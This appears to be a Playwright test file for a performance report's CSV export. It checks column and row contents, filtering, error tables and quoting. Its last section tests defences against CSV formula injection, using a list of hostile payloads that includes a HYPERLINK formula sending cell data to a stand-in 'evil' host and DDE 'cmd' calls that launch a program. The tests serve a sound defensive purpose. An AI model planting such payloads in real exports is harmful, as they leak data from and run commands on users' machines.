import { test, expect } from '@playwright/test';
import type { Locator, Page } from '@playwright/test';
import { inZone, loadClean, switchTab } from './helpers';
import * as fs from 'fs';
// The repo's one CSV reader (RFC 4180: quoted commas, quotes and line breaks, nothing trimmed).
const { parseCsv } = require('../../scripts/chart-oracle.js');

/**
 * What a downloaded CSV holds: the rows and columns on screen (FR-066), every cell read back as the CSV rules read it
 * and held to the run's own data in the page, never only counted.
 *
 * Uses Playwright's download event to capture the CSV file content.
 */

/** Click a CSV button and return the downloaded file content as string */
async function downloadCsv(page: Page, buttonLocator: Locator): Promise<string> {
  const [download] = await Promise.all([
    page.waitForEvent('download'),
    buttonLocator.click(),
  ]);
  return fs.readFileSync((await download.path())!, 'utf-8');
}

/** The file as one record a row, by column name. Every row must have the header's number of cells. */
function readTable(content: string): { header: string[]; rows: Record<string, string>[] } {
  const [header, ...lines] = parseCsv(content) as string[][];
  lines.forEach((cells, i) => expect(cells.length, `cells of row ${i + 1}: ${cells.join(' | ')}`).toBe(header.length));
  return { header, rows: lines.map((cells) => Object.fromEntries(cells.map((c, i) => [header[i], c]))) };
}

/** The page's own data, the run as Java wrote it into the report. */
const dataOf = (page: Page, field: string): Promise<any> =>
  page.evaluate((f) => (window as any).globalChartData[f], field);

/** A cell written with so many decimals and a unit is this value, within the half of its last digit it can hold. */
function expectFigure(cell: string, value: number, decimals: number, unit: string, where: string): void {
  expect(cell, where).toMatch(new RegExp('^-?\\d+' + (decimals ? `\\.\\d{${decimals}}` : '') + unit.replace('/', '\\/') + '$'));
  expect(Math.abs(Number.parseFloat(cell) - value), `${where}: ${cell} for ${value}`).toBeLessThanOrEqual(0.5 * 10 ** -decimals + 1e-6);
}

/** Throughput is written a second, or a minute or an hour where a second is too few: JMeter's rule. */
function expectRate(cell: string, perSecond: number, where: string): void {
  const [unit, seconds] = cell.endsWith('/s') ? ['/s', 1] : cell.endsWith('/min') ? ['/min', 60] : ['/h', 3600];
  expectFigure(cell, perSecond * (seconds as number), 1, unit as string, where);
}

test.describe('CSV Export — Sampler Statistics Table', () => {
  test('[R] CSV download button exists on Samplers tab', async ({ page }) => {
    await loadClean(page, 'E02');
    await switchTab(page, 'samplers');
    const csvBtn = page.locator('#samplerTable-csv');
    await expect(csvBtn).toBeVisible();
  });

  test('[C/R] every sampler is in the file, each with its own figures under all 15 columns', async ({ page }) => {
    await loadClean(page, 'E02');
    await switchTab(page, 'samplers');
    const { header, rows } = readTable(await downloadCsv(page, page.locator('#samplerTable-csv')));
    expect(header).toEqual(['Sampler', '# Samples', 'Errors', 'Error %', 'Average (ms)', 'Median (ms)', '90% Line (ms)', '95% Line (ms)',
      '99% Line (ms)', 'Min (ms)', 'Max (ms)', 'Throughput', 'Received KB/sec', 'Sent KB/sec', 'Apdex']);

    const samplers: any[] = await dataOf(page, 'samplers');
    expect(samplers.length).toBeGreaterThan(1);
    expect(rows.map((r) => r['Sampler']).sort()).toEqual(samplers.map((s) => s.name).sort());
    for (const s of samplers) {
      const row = rows.find((r) => r['Sampler'] === s.name)!;
      expect([row['# Samples'], row['Errors']], s.name).toEqual([String(s.count), String(s.errorCount)]);
      expectFigure(row['Error %'], (100 * s.errorCount) / s.count, 2, '%', s.name + ' Error %');
      expectFigure(row['Average (ms)'], s.exact?.mean ?? s.mean, 0, '', s.name + ' Average');
      const whole: [string, number][] = [['Median (ms)', s.median], ['90% Line (ms)', s.p90], ['95% Line (ms)', s.p95],
        ['99% Line (ms)', s.p99], ['Min (ms)', s.min], ['Max (ms)', s.max]];
      for (const [column, value] of whole) expectFigure(row[column], value, 0, '', `${s.name} ${column}`);
      expectRate(row['Throughput'], s.throughput, s.name + ' Throughput');
      expectFigure(row['Received KB/sec'], (s.exact?.receivedBytesPerSec ?? s.receivedBytesPerSec) / 1024, 2, '', s.name + ' Received KB/sec');
      expectFigure(row['Sent KB/sec'], (s.exact?.sentBytesPerSec ?? s.sentBytesPerSec) / 1024, 2, '', s.name + ' Sent KB/sec');
      expectFigure(row['Apdex'], s.apdex, 3, '', s.name + ' Apdex');
    }
  });

  test('[C/R] a column hidden with Columns is left out of the CSV (FR-066)', async ({ page }) => {
    await loadClean(page, 'E02');
    await switchTab(page, 'samplers');
    const csvBtn = page.locator('#samplerTable-csv');
    const all = readTable(await downloadCsv(page, csvBtn));

    // Hide Min (column id 9) as the Columns menu does
    await page.evaluate(() => (window as any).setSamplerHiddenColumns({ 9: true }));
    await page.waitForTimeout(200);

    // The file holds the columns on screen: no Min, and every other cell under its own heading still
    const without = readTable(await downloadCsv(page, csvBtn));
    expect(without.header).toEqual(all.header.filter((h) => h !== 'Min (ms)'));
    expect(without.rows).toEqual(all.rows.map(({ 'Min (ms)': _min, ...rest }) => rest));
  });

  test('[C/R] a row hidden with × is left out of the CSV (FR-066)', async ({ page }) => {
    await loadClean(page, 'E02');
    await switchTab(page, 'samplers');
    const csvBtn = page.locator('#samplerTable-csv');
    const before = readTable(await downloadCsv(page, csvBtn)).rows;

    // Hide first data row via X button
    const row = page.locator('#samplerTable tbody tr[data-sampler]:visible').first();
    const name = await row.getAttribute('data-sampler');
    await row.locator('.wir-row-hide').click({ force: true });
    await page.waitForTimeout(200);

    // The file holds the rows on screen: that one gone, the others as they were
    const after = readTable(await downloadCsv(page, csvBtn)).rows;
    expect(after.length).toBe(before.length - 1);
    expect(after).toEqual(before.filter((r) => r['Sampler'] !== name));
  });

  test('[C/R] a request unticked in the filter bar is left out of the CSV (FR-066, FR-067)', async ({ page }) => {
    await loadClean(page, 'E02');
    await switchTab(page, 'samplers');

    const csvBtn = page.locator('#samplerTable-csv');
    const before = readTable(await downloadCsv(page, csvBtn)).rows;

    // Untick the first request (the first label is the Σ Total, the whole run's own)
    const name = (await page.locator('#samplerTable tbody tr[data-sampler]:not(.transaction-child):not(.transaction-parent)')
      .first().getAttribute('data-sampler'))!;
    await page.locator(`#samplerFilterList label[data-sampler-name="${name.toLowerCase()}"] .sampler-name`).click();
    await page.waitForTimeout(400);

    const after = readTable(await downloadCsv(page, csvBtn)).rows;
    expect(after.length).toBe(before.length - 1);
    expect(after).toEqual(before.filter((r) => r['Sampler'] !== name));
  });
});

test.describe('CSV Export — Top 5 Slowest', () => {
  test('[C/R] Top 5 CSV holds the five highest P95s, highest first, with their figures', async ({ page }) => {
    await loadClean(page, 'E02');
    // In this run the five highest means are the five highest P95s, in the same order: the fastest sampler is given a mean
    // above them all, so that a list by mean is another list.
    await page.evaluate(() => {
      const samplers = (window as any).globalChartData.samplers;
      samplers.reduce((a: any, b: any) => (b.p95 < a.p95 ? b : a)).mean = 100000;
    });
    const { header, rows } = readTable(await downloadCsv(page, page.locator('#tab-summary .table-csv-btn').first()));
    expect(header).toEqual(['Rank', 'Sampler', '95% Line (ms)', 'Average (ms)', '99% Line (ms)', '# Samples', 'Error %']);
    const samplers: any[] = await dataOf(page, 'samplers');
    expect(rows.map((r) => r['Rank'])).toEqual(['1', '2', '3', '4', '5']);
    expect(rows.map((r) => Number(r['95% Line (ms)']))).toEqual(samplers.map((s) => s.p95).sort((a, b) => b - a).slice(0, 5));
    for (const row of rows) {
      const s = samplers.find((x) => x.name === row['Sampler']);
      expectFigure(row['95% Line (ms)'], s.p95, 2, '', s.name + ' 95% Line');
      expectFigure(row['Average (ms)'], s.mean, 2, '', s.name + ' Average');
      expectFigure(row['99% Line (ms)'], s.p99, 2, '', s.name + ' 99% Line');
      expect(row['# Samples'], s.name).toBe(String(s.count));
      expectFigure(row['Error %'], (100 * s.errorCount) / s.count, 2, '', s.name + ' Error %');
    }
  });
});

test.describe('CSV Export — the Errors tab', () => {
  test('[C/R] Error Details CSV holds every error record, cell for cell', async ({ page }) => {
    await loadClean(page, 'E02');
    await switchTab(page, 'errors');
    const { header, rows } = readTable(await downloadCsv(page, page.locator('#errorDetailsTable-csv')));
    expect(header).toEqual(['Time', 'Sampler', 'Response Code', 'Class', 'Response Message', 'Thread Name']);
    const records: any[] = await dataOf(page, 'errorRecords');
    const zone: string = await dataOf(page, 'reportTimeZone');
    expect(records.length).toBeGreaterThan(1);
    expect(rows).toEqual(records.map((r) => ({
      Time: inZone(r.timestamp, zone).slice(11) + '.' + String(r.timestamp % 1000).padStart(3, '0'),
      Sampler: r.sampler, 'Response Code': r.code, Class: r.errorClassLabel,
      // a failed 2xx's "OK" says nothing: the type of error stands there (E1)
      'Response Message': r.messageMeaningless ? r.errorType : r.message, 'Thread Name': r.thread,
    })));
  });

  test('[C/R] Error Summary CSV counts the error records by sampler, code and type', async ({ page }) => {
    await loadClean(page, 'E02');
    await switchTab(page, 'errors');
    const { header, rows } = readTable(await downloadCsv(page, page.locator('#errorSummaryTable-csv')));
    expect(header).toEqual(['Sampler', 'Response Code', 'Type of error', 'Class', 'Number of errors', '% in errors', '% in all samples']);
    // Counted here from the records, which hold every error of this run
    expect(await dataOf(page, 'errorRecordsTruncated')).toBeFalsy();
    const records: any[] = await dataOf(page, 'errorRecords');
    const requests: number = await dataOf(page, 'requestSampleCount');
    const groups = new Map<string, number>();
    for (const r of records) {
      const key = JSON.stringify([r.sampler, r.code, r.errorType, r.errorClassLabel]);
      groups.set(key, (groups.get(key) || 0) + 1);
    }
    const said = rows.map((r) => [JSON.stringify([r['Sampler'], r['Response Code'], r['Type of error'], r['Class']]), Number(r['Number of errors'])]);
    expect(Object.fromEntries(said)).toEqual(Object.fromEntries(groups));
    expect(rows.length).toBe(groups.size);
    for (const r of rows) {
      const n = Number(r['Number of errors']), where = `${r['Sampler']} ${r['Response Code']}`;
      expectFigure(r['% in errors'], (100 * n) / records.length, 2, '%', where + ' % in errors');
      expectFigure(r['% in all samples'], (100 * n) / requests, 2, '%', where + ' % in all samples');
    }
  });

  /* Text with the characters the CSV rules are about, put into a row as the results file would bring it. */
  async function errorDetailsWith(page: Page, sampler: string, message: string): Promise<Record<string, string>[]> {
    await loadClean(page, 'E02');
    await switchTab(page, 'errors');
    await page.locator('#errorDetailsTable tbody tr.error-row-main').first().evaluate((row, [name, said]) => {
      row.setAttribute('data-sampler', name);
      (row as HTMLTableRowElement).cells[1].textContent = name;
      (row as HTMLTableRowElement).cells[4].textContent = said;
    }, [sampler, message]);
    return readTable(await downloadCsv(page, page.locator('#errorDetailsTable-csv'))).rows;
  }

  test('[C/R] a comma, a quote mark and a line break inside a cell come back as they were', async ({ page }) => {
    const sampler = 'GET /search?q=a,b;"c" \'d\'', message = 'line one, "quoted"\nline two\n""';
    const rows = await errorDetailsWith(page, sampler, message);
    expect(rows.length).toBe((await dataOf(page, 'errorRecords')).length);
    expect([rows[0]['Sampler'], rows[0]['Response Message']]).toEqual([sampler, message]);
  });

  test('[C/R] spaces at the ends of a name and a message come back as they were', async ({ page }) => {
    // F-387, open: the error tables' CSV trims each cell. Expected to fail until that is repaired; then drop this line.
    test.fail();
    const rows = await errorDetailsWith(page, ' GET /spaced ', ' spaced out  ');
    expect([rows[0]['Sampler'], rows[0]['Response Message']]).toEqual([' GET /spaced ', ' spaced out  ']);
  });
});

test.describe('CSV Export — Comparison Table', () => {
  test('[C/R] Comparison CSV holds this run\'s figures and the verdict of every sampler of both runs [CMP]', async ({ page }) => {
    await loadClean(page, 'CMP');
    await switchTab(page, 'compare');
    await page.waitForTimeout(300);
    const { header, rows } = readTable(await downloadCsv(page, page.locator('#comparisonTable-csv')));
    expect(header).toEqual(['Sampler', 'Status', '# Samples', 'Errors', 'Error %', 'Average (ms)', 'Median (ms)', '90% Line (ms)',
      '95% Line (ms)', '99% Line (ms)', 'Min (ms)', 'Max (ms)', 'Throughput', 'Received KB/sec']);
    const samplers: any[] = await dataOf(page, 'samplers');
    const diffs: any[] = await dataOf(page, 'comparisonDiffs');
    // CMP compares one plan with itself, so both runs have every sampler
    expect(rows.map((r) => r['Sampler']).sort()).toEqual(samplers.map((s) => s.name).sort());
    for (const s of samplers) {
      const row = rows.find((r) => r['Sampler'] === s.name)!;
      const d = diffs.find((x) => x.name === s.name);
      expect(row['Status'], s.name).toBe(d.regression ? 'REGRESSION' : 'OK');
      // The change against the baseline, a small number beside the figure on screen, is not in the cell
      expect([row['# Samples'], row['Errors']], s.name).toEqual([String(s.count), String(s.errorCount)]);
      expectFigure(row['Error %'], (100 * s.errorCount) / s.count, 2, '%', s.name + ' Error %');
      // Average, throughput and KB/sec from the two-decimal figures this table is given, which can read one unit off the
      // run's own (F-173, open): compare-known-answers.spec.ts holds that difference, this test the file.
      expectFigure(row['Average (ms)'], d.currMean, 0, '', s.name + ' Average');
      const whole: [string, number][] = [['Median (ms)', s.median], ['90% Line (ms)', s.p90], ['95% Line (ms)', s.p95],
        ['99% Line (ms)', s.p99], ['Min (ms)', s.min], ['Max (ms)', s.max]];
      for (const [column, value] of whole) expectFigure(row[column], value, 0, '', `${s.name} ${column}`);
      expectRate(row['Throughput'], d.currThroughput, s.name + ' Throughput');
      expectFigure(row['Received KB/sec'], d.currRecvKBs, 2, '', s.name + ' Received KB/sec');
    }
  });
});

/**
 * CSV formula (DDE) injection — SEC-2 / FE-3 / LIST-2.
 *
 * Sampler labels, response messages, URLs and response bodies reach the CSV
 * exporters from the test plan and from the system under test. Excel strips the
 * text qualifier before evaluating, so quoting alone does not stop a cell whose
 * text begins with = + - @ from executing as a formula.
 */
test.describe('CSV Export — formula injection', () => {
  const HOSTILE = [
    '=HYPERLINK("http://evil/"&A1,"click")',
    '+cmd|\'/c calc\'!A1',
    '-2+3+cmd|\'/c calc\'!A1',
    '@SUM(1+1)*cmd|\'/c calc\'!A1',
    '\tleading tab',
    '\rleading cr',
  ];

  test('[C/R] csvQuote prefixes a quote so hostile cells are inert text', async ({ page }) => {
    await loadClean(page, 'E02');
    const quoted = await page.evaluate(
      (vals) => vals.map((v) => (window as any).csvQuote(v)),
      HOSTILE,
    );
    quoted.forEach((cell, i) => {
      // Strip the CSV text qualifier the way a spreadsheet does, then check the
      // first character can no longer start a formula.
      const inner = cell.replace(/^"|"$/g, '');
      expect(inner.charAt(0), `hostile value #${i} must not start a formula`).toBe("'");
    });
  });

  test('[C/R] csvQuote leaves plain numbers (incl. negative deltas) numeric', async ({ page }) => {
    await loadClean(page, 'E02');
    const quoted = await page.evaluate(
      () => ['-12.34', '0', '42', '1.5e3', '-0.001'].map((v) => (window as any).csvQuote(v)),
    );
    expect(quoted).toEqual(['"-12.34"', '"0"', '"42"', '"1.5e3"', '"-0.001"']);
  });

  test('[C/R] csvQuote still escapes embedded quotes and handles null', async ({ page }) => {
    await loadClean(page, 'E02');
    const out = await page.evaluate(() => {
      const q = (window as any).csvQuote;
      return { quotes: q('say "hi"'), nul: q(null), undef: q(undefined), plain: q('GET /users') };
    });
    expect(out.quotes).toBe('"say ""hi"""');
    expect(out.nul).toBe('""');
    expect(out.undef).toBe('""');
    expect(out.plain).toBe('"GET /users"');
  });

  test('[C/R] a hostile sampler name is neutralized in a real export', async ({ page }) => {
    await loadClean(page, 'E02');
    await switchTab(page, 'samplers');

    // Plant a formula payload as a sampler name (the row's own name, which the CSV writes), then export.
    await page.evaluate(() => {
      const row = document.querySelector('#samplerTable tbody tr[data-sampler]:not(.transaction-child)') as HTMLElement;
      row.setAttribute('data-sampler', '=HYPERLINK("http://evil/","x")');
      (row.querySelector('.sampler-name-text') as HTMLElement).textContent = '=HYPERLINK("http://evil/","x")';
    });

    const csvBtn = page.locator('#samplerTable-csv');
    const content = await downloadCsv(page, csvBtn);

    expect(content).toContain('"\'=HYPERLINK');
    // The raw, evaluable form must not appear as a cell start anywhere.
    expect(content).not.toContain('"=HYPERLINK');
  });
});
